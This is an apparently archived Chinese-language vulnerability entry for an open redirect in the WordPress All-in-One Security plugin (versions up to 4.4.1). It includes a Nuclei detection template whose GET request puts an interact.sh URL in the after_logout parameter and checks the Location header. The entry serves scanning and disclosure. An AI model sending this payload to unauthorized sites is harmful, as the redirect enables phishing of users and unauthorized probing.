---
title: 'wp-security-open-redirect: WordPress All-in-One Security <=4.4.1 - Open Redirect'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress All-in-One Security
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-security-open-redirect.yaml
biupoc_url: https://poc.biu.life/ti/BXhQ-J96lUxev47CcGORFIMQv5ymM7-l0ez_n7u8NGTwxq95qhkmble84JYv7icbaCo1us2seVZ9ynpvv6F7tmWhBw_4z2geuiGAxoQ2eMX6WIe_mrVQ5xQ67lP_
references:
- https://wpscan.com/vulnerability/467673ad-d0ad-46a3-80c7-8ebb3813a4b3/
- https://github.com/projectdiscovery/nuclei-templates/issues/4334
- https://www.pluginvulnerabilities.com/2019/10/08/vulnerability-details-open-redirect-in-all-in-one-wp-security/
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-all-in-one-security-aios-security-and-firewall-open-redirect-4-4-1/
- https://github.com/Mad-robot/wordpress-exploits/blob/master/plugins/All%20In%20One%20WP%20Security%20%26%20Firewall%20open%20redirect.md
- https://s4e.io/tools/wordpress-all-in-one-security-open-redirect
- https://www.pluginvulnerabilities.com/2022/04/12/vulnerability-details-authenticated-open-redirect-in-all-in-one-wp-security/
---

# wp-security-open-redirect: WordPress All-in-One Security <=4.4.1 - Open Redirect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/BXhQ-J96lUxev47CcGORFIMQv5ymM7-l0ez_n7u8NGTwxq95qhkmble84JYv7icbaCo1us2seVZ9ynpvv6F7tmWhBw_4z2geuiGAxoQ2eMX6WIe_mrVQ5xQ67lP_) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress All-in-One Security
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress All-in-One Security plugin through 4.4.1 contains an open redirect vulnerability which can expose the actual URL of the hidden login page feature. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: wp-security-open-redirect

info:
  name: WordPress All-in-One Security <=4.4.1 - Open Redirect
  author: akincibor
  severity: medium
  description: |
    WordPress All-in-One Security plugin through 4.4.1 contains an open redirect vulnerability which can expose the actual URL of the hidden login page feature. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.
  remediation: Upgrade to 4.4.2 or later.
  reference:
    - https://wpscan.com/vulnerability/9898
    - https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-all-in-one-wp-security-firewall-open-redirect-4-4-1
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 6.1
    cwe-id: CWE-601
  metadata:
    verified: true
    max-request: 1
  tags: wp-plugin,redirect,wordpress,wp,wpscan,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/?aiowpsec_do_log_out=1&after_logout=https://interact.sh"

    matchers:
      - type: regex
        part: header
        regex:
          - '(?m)^(?:Location\s*?:\s*?)(?:https?:\/\/|\/\/|\/\\\\|\/\\)(?:[a-zA-Z0-9\-_\.@]*)interact\.sh\/?(\/|[^.].*)?$' # https://regex101.com/r/L403F0/1
# digest: 4b0a00483046022100a9f7b22f1b454573d09ab301f7ac8a99b3f8d26b9ad50ce28c539566de8005c7022100b8d8cbcfd2fa55a7db261aa7138b2b508e8e98d59069125a3eea8013d951aab1:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-security-open-redirect-wordpress-all-in-one-security-4-4-1-open-redirect.yaml`](../../pocs/2025/2025_wp-security-open-redirect-wordpress-all-in-one-security-4-4-1-open-redirect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-security-open-redirect.yaml
- https://wpscan.com/vulnerability/467673ad-d0ad-46a3-80c7-8ebb3813a4b3/
- https://github.com/projectdiscovery/nuclei-templates/issues/4334
- https://www.pluginvulnerabilities.com/2019/10/08/vulnerability-details-open-redirect-in-all-in-one-wp-security/
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-all-in-one-security-aios-security-and-firewall-open-redirect-4-4-1/
- https://github.com/Mad-robot/wordpress-exploits/blob/master/plugins/All%20In%20One%20WP%20Security%20%26%20Firewall%20open%20redirect.md
- https://s4e.io/tools/wordpress-all-in-one-security-open-redirect
- https://www.pluginvulnerabilities.com/2022/04/12/vulnerability-details-authenticated-open-redirect-in-all-in-one-wp-security/
